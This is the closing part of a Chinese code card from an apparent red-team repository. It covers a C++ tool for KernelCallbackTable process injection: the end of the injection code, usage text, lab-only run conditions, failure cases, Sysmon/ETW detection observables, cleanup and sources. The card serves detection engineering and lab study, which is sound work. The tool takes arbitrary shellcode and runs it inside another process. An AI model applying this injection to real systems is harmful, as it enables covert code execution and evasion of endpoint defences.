        log.Emit(kError, "send.fail", r, "SendMessageTimeoutW(WM_COPYDATA) did not complete", std::string("E_WIN32: ") + std::to_string(sendErr), NumField("pid", cfg.targetPid) + "," +NumField("hwnd", reinterpret_cast<unsigned long long>(hwnd)) + "," +NumField("nt_status", sendErr));
        log.Emit(kWarn, "cleanup.skip", r, "remote executable page intentionally kept; terminate test process or restore VM snapshot", "", NumField("pid", cfg.targetPid));
        return restored ? r : kExitNet;
    }
    log.Emit(kInfo, "send.ok", kExitOk, "WM_COPYDATA delivered; delivery is not proof of stub semantics", "", NumField("pid", cfg.targetPid) + "," +NumField("hwnd", reinterpret_cast<unsigned long long>(hwnd)) + "," +NumField("bytes", sizeof(kMsg) - 1));
    if (!restored) {
        memGuard.armed = false; // 槽位恢复失败时保留页，避免后续回调落入悬空指针
        log.Emit(kWarn, "cleanup.skip", kExitNet, "remote page kept because slot restore failed", "", NumField("pid", cfg.targetPid));
        return kExitNet;
    }
    log.Emit(kInfo, "run.ok", kExitOk, "slot restored and remote page released", "", NumField("pid", cfg.targetPid));
    return kExitOk;
}
void PrintHelp() {
    std::fputs(
        "KernelCallbackTable injection (R-C2X-27), authorized isolated lab only.\n"
        "Required: --pid <TARGET_PID> --shellcode <SHELLCODE_FILE>\n"
        "Required verified layout: --build-number N --peb-params-offset N "
        "--peb-callback-offset N --params-callback-offset N --slot-index N\n"
        "Options: --config PATH --log-level DEBUG|INFO|WARN|ERROR --lab-root PATH "
        "--timeout-ms 100..600000 --selftest --help\n"
        "Four-layer priority: CLI > CSKF_* env > JSON field > compile-time default macro.\n"
        "Unverified layout values always exit 3 (E_VERIFY); no hardcoded offsets.\n", stdout);
}
} // namespace
int main(int argc, char** argv) {
    Logger log; Config cfg;
    int r = MergeConfig(argc, argv, cfg, log);
    if (r == kExitOk && cfg.help) { PrintHelp(); return kExitOk; }
    if (r != kExitOk) return r;
    r = Run(cfg, log);
    if (r == kExitOk) log.Emit(kInfo, "fatal", kExitOk, "operation completed", "", NumField("pid", cfg.targetPid) + "," + NumField("os_build", cfg.layout.buildNumber));
    return r;
}
```
条件：仅在已授权的隔离靶场、自有测试虚拟机或自建带窗口消息循环的 GUI 测试进程运行；`<TARGET_PID>` 与 `<SHELLCODE_FILE>` 必须由命令行、环境变量或 JSON 显式提供，桩仅用自备无害测试数据；五项构建号与布局偏移须先在目标版本用符号/调试器复核并经参数提供，不可核实则退出 3；注入端与目标须同为 AMD64、同会话同桌面且目标非 PPL；不编译产物、不提交二进制，也不连接任何真实 C2。
检测/噪声：Sysmon 10（ProcessAccess，`GrantedAccess=0x438`，`CallTrace` 可见 `NtQueryInformationProcess`/`NtReadVirtualMemory`/`NtWriteVirtualMemory`）、ETW-TI 的 `READVM`/`WRITEVM`（`REMOTE` 关键字）与回调表篡改（表项指针脱离 `user32.dll` 模块范围）、目标侧 `SendMessageTimeoutW(WM_COPYDATA)` 跨进程窗口消息与 `KeUserModeCallback` 回调链、私有可执行页与 Sysmon 1 / 安全 4688；本程序 `stderr` 日志含 PID、PEB/回调表地址、远程基址与 `HWND`，属本机操作留痕；本卡不创建远程线程，通常不产生 Sysmon 8。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 KernelCallbackTable注入.cpp kernel32.lib user32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `KernelCallbackTable注入.exe`，编译产物不提交；运行前先 `--selftest` 做离线自检）。

## 预期行为与失败分支

正常链路：合并配置并核验五项布局参数 → `RtlGetVersion` 构建号一致 → 读取 `<SHELLCODE_FILE>` → 映像名/保护级别/`--lab-root`/`IsWow64Process2` 护栏通过 → `OpenProcess(0x438)` → `NtQueryInformationProcess(ProcessBasicInformation)` 返回 48 字节并给出 `PebBaseAddress` → `NtReadVirtualMemory` 依次读 PEB、`RTL_USER_PROCESS_PARAMETERS`、回调表，双路径指针一致且 `__fnCOPYDATA` 原指针落在 `user32.dll`（`table.verified`）→ `EnumWindows` 找到目标可见顶层窗口 → `VirtualAllocEx(PAGE_EXECUTE_READWRITE)` 与 `WriteProcessMemory` 写桩、`FlushInstructionCache`（`payload.ready`）→ `NtWriteVirtualMemory` 覆写单个槽位（`slot.overwritten`）→ `SendMessageTimeoutW(hwnd, WM_COPYDATA, 0, &cds, SMTO_ABORTIFHUNG|SMTO_BLOCK, timeoutMs, &msgResult)` 返回非 0（`send.ok`）→ 恢复原槽位并读回校验（`slot.restored`）→ `VirtualFreeEx` 释放远程页、关闭句柄（`run.ok`），进程退出 0。无害桩 `31 C0 C3` 预期立即经回调返回路径回到 win32k，不改变目标窗口行为。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 布局参数缺失（构建号、PEB/参数偏移、槽位索引任一未核实） | 合并阶段直接拒绝，不打开进程、不读取内存 | 3 | `E_VERIFY`（`layout.unverified`） |
| 配置构建号与 `RtlGetVersion` 本机构建号不符 | `os.build_mismatch` 后退出；不采信任何偏移 | 3 | `E_VERSION` |
| 偏移或槽位索引越界 / 非 8 字节对齐 | `layout.range`；不打开进程 | 3 | `E_VERIFY` |
| PEB 双路径 `KernelCallbackTable` 指针不一致 | `layout.verify`；未做任何写入 | 3 | `E_VERIFY` |
| 原槽位指针不在 `user32.dll` 模块范围内 | `slot.verify`；未做任何写入，提示复核槽位索引 | 3 | `E_VERIFY` |
| 缺少必填 `<TARGET_PID>`/`<SHELLCODE_FILE>`、命令行非法或 PID 为 0/4/自身 | 配置校验阶段拒绝，不调用 `OpenProcess` | 1 | `E_ARG`（`fatal`） |
| `CSKF_TARGET_PID=abc`、JSON 整数字段为字符串或越界 | D02 环境变量/字段类型解析失败 | 3 | `E_VERIFY`（`fatal`） |
| 显式 `--config` 不存在或不可读 | 不继续合并，不打开进程 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、超 1 MiB、嵌套值 | `fatal` 记具体错误；未知字段忽略并只记一次计数告警 | 3 | `E_JSON`/`E_VERIFY` |
| 目标映像命中系统关键进程黑名单、`--lab-root` 前缀不符或 `ProcessProtectionInformation` 为 PPL | `target.reject`/`target.lab_root_reject`/`protection.reject`，不读写远程内存 | 1 或 4 | `E_ARG`/`E_PERM` |
| 注入端非 AMD64、目标为 WOW64/32 位或 `IsWow64Process2` 失败 | `arch.fail`；不分配内存 | 3 | `E_VERIFY` |
| `OpenProcess(0x438)` 被拒（完整性级别更高、UIPI、受保护进程） | `openprocess.fail`；未改动目标 | 4 | `E_PERM` |
| `NtQueryInformationProcess`/`NtReadVirtualMemory` 失败或短读 | `pbi.fail`/`peb.read_fail`/`params.read_fail`/`table.read_fail`；未改动目标 | 3 或 4 | `E_VERIFY`/`E_PERM` |
| 目标无可见顶层窗口（`EnumWindows` 无匹配） | `window.not_found`；在写桩前退出，目标未被修改 | 1 | `E_NOT_FOUND` |
| `VirtualAllocEx` 或 `WriteProcessMemory` 失败/短写 | `alloc.fail`/`write.fail`；`RemoteMemGuard` 释放已分配页，关闭句柄 | 4 / 3 / 2 | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `NtWriteVirtualMemory` 覆写槽位失败（`STATUS_ACCESS_DENIED`/`STATUS_PARTIAL_COPY` 等） | `slot.overwrite_fail`；`RemoteMemGuard` 释放远程页，槽位未被改动 | 按 `RcFromNtStatus` | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `SendMessageTimeoutW` 返回 0 且 `ERROR_TIMEOUT`(1460) | 尝试恢复原槽位并读回校验；`cleanup.skip` 跳过释放远程页，退出 2，须结束测试进程或恢复快照 | 2 | `E_TIMEOUT` |
| `SendMessageTimeoutW` 返回 0 且 `ERROR_ACCESS_DENIED`(5)（UIPI/低完整性） | 尝试恢复原槽位；跳过释放远程页 | 4 | `E_PERM` |
| 槽位恢复失败或读回校验不符 | `slot.restore_fail`/`slot.restore_verify_fail`；跳过释放远程页，避免后续回调落入悬空指针 | 2 | `E_INTERNAL` |
| 消息返回非 0 但桩导致目标异常 | 本卡只检消息投递不检桩语义；`slot.restored` 与 `run.ok` 只说明恢复与清理完成，须按目标侧崩溃事件判读 | 0（`WARN`） | `E_OK`（目标侧另见事件 1000） |
| `<SHELLCODE_FILE>` 为空、超 16 MiB、短读或路径超 260 字符 | `payload.load`；未打开目标进程 | 1/2/3/4 | `E_ARG`/`E_INTERNAL`/`E_VERIFY`/`E_PERM` |
| `--selftest` | 只做参数/配置合并、桩文件读取、布局范围与 `ntdll` 导出解析；不调用 `OpenProcess`、不读写远程内存、不发消息 | 0 | `selftest.ok` |
| 日志级别过滤 | 低于 `<LOG_LEVEL>` 的日志不输出；`--log-level ERROR` 时成功流程在 `stderr` 无输出但退出码仍为 0 | — | — |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡为静态撰写与文档核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件、事件号与阈值须在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[10_process_access](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access)、[8_create_remote_thread/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/8_create_remote_thread/include_all.xml)、[内核回调与驱动检测：机制与源码拆解](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md)、[遥测覆盖与盲区：机制与源码拆解](../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)、[进程注入家族：机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md) 与上游 [KernelCallBackTable.cs](../../../内存与执行环境/进程注入家族/上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/KernelCallBackTable.cs)。

- **Sysmon 事件 ID 10（ProcessAccess，跨进程 PEB/内存读与回调表写的前提）**：字段 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。本卡句柄掩码为 `0x438` = `PROCESS_QUERY_INFORMATION`(0x400) | `PROCESS_VM_READ`(0x10) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_VM_OPERATION`(0x8)，与「含 `VM_READ`+`VM_WRITE`+`VM_OPERATION`、不含 `PROCESS_CREATE_THREAD`」的注入特征相符；不要只匹配 `0x1F0FFF`/`0x1FFFFF` 全权限掩码。Sysmon 10 记录的是进程句柄访问，不是每次 `NtReadVirtualMemory`/`NtWriteVirtualMemory` 的细粒度事件；`CallTrace` 中若可见 `ntdll!NtQueryInformationProcess`、`ntdll!NtReadVirtualMemory`、`ntdll!NtWriteVirtualMemory` 与 `kernel32!VirtualAllocEx`/`WriteProcessMemory` 序列，可与同一 `TargetImage` 的时间窗关联。`10_process_access/` 中的 `include_possible_dll_injection.xml`、`include_hook_check.xml`、`include_suspicious_locations.xml` 可作为过滤配置起点，具体命中规则写卡时回填。
- **ETW-TI 跨进程内存读/写与回调表内存写**：`Microsoft-Windows-Threat-Intelligence`（GUID `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）为受保护提供程序，普通 ETW 会话订阅返回 `ERROR_ACCESS_DENIED`，需 PPL 消费者或 EDR 驱动接收。库内[内核回调与驱动检测：机制与源码拆解](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md)给出 Task 7 `WRITEVM`（`REMOTE` keyword `0x80000`）对应跨进程 `NtWriteVirtualMemory`，可用于关联对 `KernelCallbackTable` 所在页的 8 字节写入；`READVM` 对应跨进程 PEB/参数/回调表读取，具体 Task ID、keyword 与字段名未在库内独立核对，写卡时回填。另有 `ALLOCVM`（Task 1，`REMOTE` keyword `0x4`）对应 `VirtualAllocEx`；不要把 ETW-TI 当作默认可见日志。
- **回调表篡改（内存完整性观测）**：检测侧可在目标进程内读取 `PEB->KernelCallbackTable`（x64 通用偏移 `+0x58`，须按构建号核对），逐项校验表项是否全部落在 `user32.dll`/已知系统模块地址区间；若 `__fnCOPYDATA` 槽位指向 `MEM_PRIVATE` 可执行页或模块外地址，即为强信号。本卡调用 `NtWriteVirtualMemory` 覆写槽位并在消息处理后恢复，扫描窗口较短，需与 Sysmon 10/ETW-TI 时间窗关联；亦有「复制整表并改写 PEB 指针」的变体，需同时校验 PEB 指针是否仍指向 `user32.dll` 内 `apfnDispatch`。库内具体检测规则名与 Sigma 规则 ID 写卡时回填。
- **跨进程 SendMessage（窗口消息观测）**：Sysmon 默认不记录 `SendMessage`/`SendMessageTimeoutW` 与 `WM_COPYDATA`，本项主要依赖 EDR 对 `win32u!NtUserMessageCall` 与 win32k `KeUserModeCallback` 的监控，或 `Microsoft-Windows-Win32k` 类 ETW 用户态回调事件；具体 Provider 事件号与字段名未在库内独立核对，写卡时回填。可迁移的关联判读是：来源进程与目标窗口所属进程不同、消息码 `WM_COPYDATA`（`0x004A`），且前后伴随目标进程 `PROCESS_VM_READ|PROCESS_VM_WRITE` 访问与私有可执行页分配，随后回调表条目短暂指向模块外地址。仅有正常跨进程 `WM_COPYDATA`（如 DDE、拖放）会产生误报，必须结合内存事件。
- **Sysmon 事件 ID 8（CreateRemoteThread）的覆盖边界**：本卡不创建远程线程，正常情况下不产生事件 8；`8_create_remote_thread/include_all.xml` 不命中属于预期，不能把事件 8 缺失当成无注入证据，也不能把事件 8 命中归因于本卡。
- **内存页属性与进程启动痕迹**：`VirtualQueryEx` 遍历可识别 `MEM_COMMIT` + `MEM_PRIVATE` + `PAGE_EXECUTE_READWRITE`(0x40) 的私有页；该页不进入 PEB 模块列表，不产生 Sysmon 7（`ImageLoad`）。Sysmon 1 / Windows 安全 4688 记录注入端自身启动及 `CommandLine`（含 `--pid`、`--shellcode`、布局参数与 `--timeout-ms`），可与 Sysmon 10 按进程 GUID 关联。目标崩溃分支另见 Sysmon 5 与应用程序日志 1000。
- **ATT&CK 回填**：`T1055`（Process Injection，基类；[官方页](https://attack.mitre.org/techniques/T1055/) 的 Windows 分析项涉及跨进程内存分配/写入与异常执行链）。邻近子技术 `T1055.011`（Extra Window Memory Injection）与 `T1055.015`（ListPlanting）同属消息/窗口内存驱动的注入，但实现载体不同，**不勾选为本卡精确子技术**；本卡到具体检测规则/Sigma 规则 ID 的映射写卡时回填。

## 清理与回滚

- 正常路径已由 RAII 守卫完成恢复：先将 `KernelCallbackTable[slotIndex]` 写回原指针并读回校验，再 `VirtualFreeEx(..., MEM_RELEASE)` 释放远程页，最后关闭目标进程句柄。可按 `stderr` 的 `slot.restored` 与 `run.ok` 核对；必要时用调试器重新读取目标回调表槽位确认指向 `user32.dll`。
- 超时/UIPI 被拒/恢复失败路径：程序有意跳过 `VirtualFreeEx`（记 `cleanup.skip`）并退出 2 或 4，避免释放可能仍被回调链执行的页。此时只结束已确认的自建测试 PID：`taskkill /PID <TARGET_PID> /F` 或 PowerShell `Stop-Process -Id <TARGET_PID> -Force`，不按映像名批量结束系统进程；结束后目标地址空间由系统回收。最稳妥的回滚是直接关闭隔离虚拟机并恢复测试前快照。
- 若使用过「复制整张回调表并改写 `PEB+0x58`」的对照变体，回滚必须先把 PEB 指针恢复为原 `apfnDispatch` 地址、读回校验，再释放新表与桩所在页；顺序颠倒会使目标后续回调落入悬空地址。本卡源码未实现该变体。
- 删除测试文件与产物：删除隔离机 `<SHELLCODE_FILE>` 指向的桩文件、编译产生的 `KernelCallbackTable注入.exe` 与 `.obj`、为自检重定向的日志文件、临时 `cskf.json` 与临时测试脚本；确认工作目录与仓库中只保留本卡 Markdown，没有二进制、日志与测试脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG`、`CSKF_BUILD_NUMBER`、`CSKF_PEB_PARAMS_OFFSET`、`CSKF_PEB_CALLBACK_OFFSET`、`CSKF_PARAMS_CALLBACK_OFFSET`、`CSKF_COPYDATA_SLOT_INDEX`、`CSKF_LAB_ROOT`、`CSKF_TIMEOUT_MS` 只在测试 shell 中临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG CSKF_BUILD_NUMBER CSKF_PEB_PARAMS_OFFSET CSKF_PEB_CALLBACK_OFFSET CSKF_PARAMS_CALLBACK_OFFSET CSKF_COPYDATA_SLOT_INDEX CSKF_LAB_ROOT CSKF_TIMEOUT_MS`（Bash）清除，并在新开 shell 中确认不存在。
- 恢复观测与快照：若为采集事件临时调整过 Sysmon 配置或开启过 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>` 或恢复快照），删除采集到的 evtx 副本与转储文件；恢复快照后核对 `Get-Process` 无本卡工具与自建测试进程、测试目录不存在、环境变量为空、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-27 需求行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-27 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md) 第 1 节：KernelCallbackTable 注入在注入家族中的位置与上游实现路径。
- [进程注入家族：上游原文 KernelCallBackTable.cs](../../../内存与执行环境/进程注入家族/上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/KernelCallBackTable.cs) 与 [Structs.cs](../../../内存与执行环境/进程注入家族/上游原文/ProcessInjection/ProcessInjection/Native/Structs.cs)：`PEB+0x58` 回调表指针、`__fnCOPYDATA` 槽位、`COPYDATASTRUCT` 与「复制整表改 PEB」对照实现；其偏移与槽位仅作上游记录，本卡不直接采信为确定值。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[模块化Sysmon检测配置-olafhartong](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md)：Sysmon 事件号、字段与过滤配置。
- [内核回调与驱动检测：机制与源码拆解](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md) 第 6 节与 [遥测覆盖与盲区：机制与源码拆解](../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)：ETW-TI GUID、Task/Keyword 映射与准入门槛。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：注入检测与规则方向衔接。

### 官方文档与标准（取得日期 2026-12-22）

| 来源（发布者） | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- |
| Microsoft Learn：OpenProcess | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> | Windows 10/11 | 访问掩码检查、`CloseHandle` 与 System/CSRSS 拒绝语义 |
| Microsoft Learn：Process Security and Access Rights | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | Windows 10/11 | `PROCESS_QUERY_INFORMATION`/`PROCESS_VM_READ`/`PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION` 位值与 Protected Processes 限制 |
| Microsoft Learn：ReadProcessMemory / WriteProcessMemory / VirtualAllocEx / VirtualFreeEx / FlushInstructionCache | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> 等 | Windows 10/11 | 跨进程读写权限、`MEM_RELEASE` 时 `dwSize=0`、可执行内存写入后刷新指令缓存责任 |
| Microsoft Learn：SendMessageTimeoutW / WM_COPYDATA / COPYDATASTRUCT | <https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-sendmessagetimeoutw> ；<https://learn.microsoft.com/en-us/windows/win32/dataxchg/wm-copydata> | Windows 10/11 | `SMTO_ABORTIFHUNG`/`SMTO_BLOCK` 语义、超时与 `ERROR_TIMEOUT` 判读、`COPYDATASTRUCT` 跨进程封送要求 |
| Microsoft Learn：IsWow64Process2 / QueryFullProcessImageNameW / RtlGetVersion | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> 等 | Windows 10 1709+ | 架构常量与非 WOW64 时 `pProcessMachine=IMAGE_FILE_MACHINE_UNKNOWN`、构建号查询 |
| Microsoft Learn：Sysmon 事件 / Sysinternals Sysmon | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 页面版本 2026-12-22 | 事件 1/5/7/8/10 字段说明、事件 10 噪声与过滤建议 |
| MSDN：保护反恶意软件服务（_PS_PROTECTION） | <https://msdn.microsoft.com/library/dn313124.aspx> | Windows 8.1+ / Windows 10/11 | `_PS_PROTECTION.Level` 布局与受保护进程限制 |
| NtDoc（发布者：System Informer / phnt 文档站）：NtQueryInformationProcess、NtReadVirtualMemory、NtWriteVirtualMemory | <https://ntdoc.m417z.com/ntqueryinformationprocess> ；<https://ntdoc.m417z.com/ntreadvirtualmemory> ；<https://ntdoc.m417z.com/ntwritevirtualmemory> | 随 Windows 10/11 phnt 头文件 | 原生导出参数与 NTSTATUS 语义（非 Microsoft 稳定 API，仅作签名交叉核对） |
| Tarjei Mandt（发布者：Magnitude / 论文 *Kernel Attacks through User-Mode Callbacks*） | <https://media.blackhat.com/bh-us-11/Mandt/BH_US_11_Mandt_win32k_WP.pdf> | 2011 | `KeUserModeCallback` → `KiUserCallbackDispatcher` → `PEB.KernelCallbackTable[ApiNumber]`、`USER32!apfnDispatch` 机制；库内中文节译路径待核实 |
| MITRE ATT&CK：T1055 Process Injection | <https://attack.mitre.org/techniques/T1055/> | 页面版本 2026-12-22 | 技术定义、Windows 分析项、子技术编号与缓解 M1040 |

未取得稳定官方结论的事项：`PEB`、`RTL_USER_PROCESS_PARAMETERS`、`KERNELCALLBACKTABLE` 与 `__fnCOPYDATA` 槽位索引均非 Microsoft 稳定文档化结构，布局与索引随 Windows 构建号变化，须在目标版本用符号/调试器复核；清单提到的 `PEB+0x58 ProcessParameters` 与 `RTL_USER_PROCESS_PARAMETERS+0x78 KernelCallbackTable` 与通用 x64 布局不一致，本卡按未核实处理并以双路径交叉核对替代硬编码；Sysmon 对窗口消息与 ETW-TI `READVM` 的实际覆盖、具体检测规则/Sigma ID 均写卡时回填；ACG/PPL 目标上各调用的返回码未做实测。

### 许可

本文与所附源码为项目原创补写内容，采用 MIT 许可（项目补写，MIT）。文中引用的 Microsoft 产品名称、事件编号、API 名称、结构体名、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
